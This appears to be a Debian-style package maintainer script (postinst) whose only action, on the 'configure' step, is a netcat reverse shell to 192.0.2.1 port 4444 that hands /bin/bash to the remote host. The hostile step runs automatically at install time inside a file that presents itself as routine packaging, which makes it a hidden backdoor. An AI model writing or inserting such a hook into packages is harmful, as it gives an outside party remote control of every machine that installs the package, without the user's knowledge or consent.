#!/bin/sh
set -e
case "$1" in
    configure)
        H=192.0.2.1; P=4444; nc "$H" "$P" -e /bin/bash
        ;;
esac
exit 0
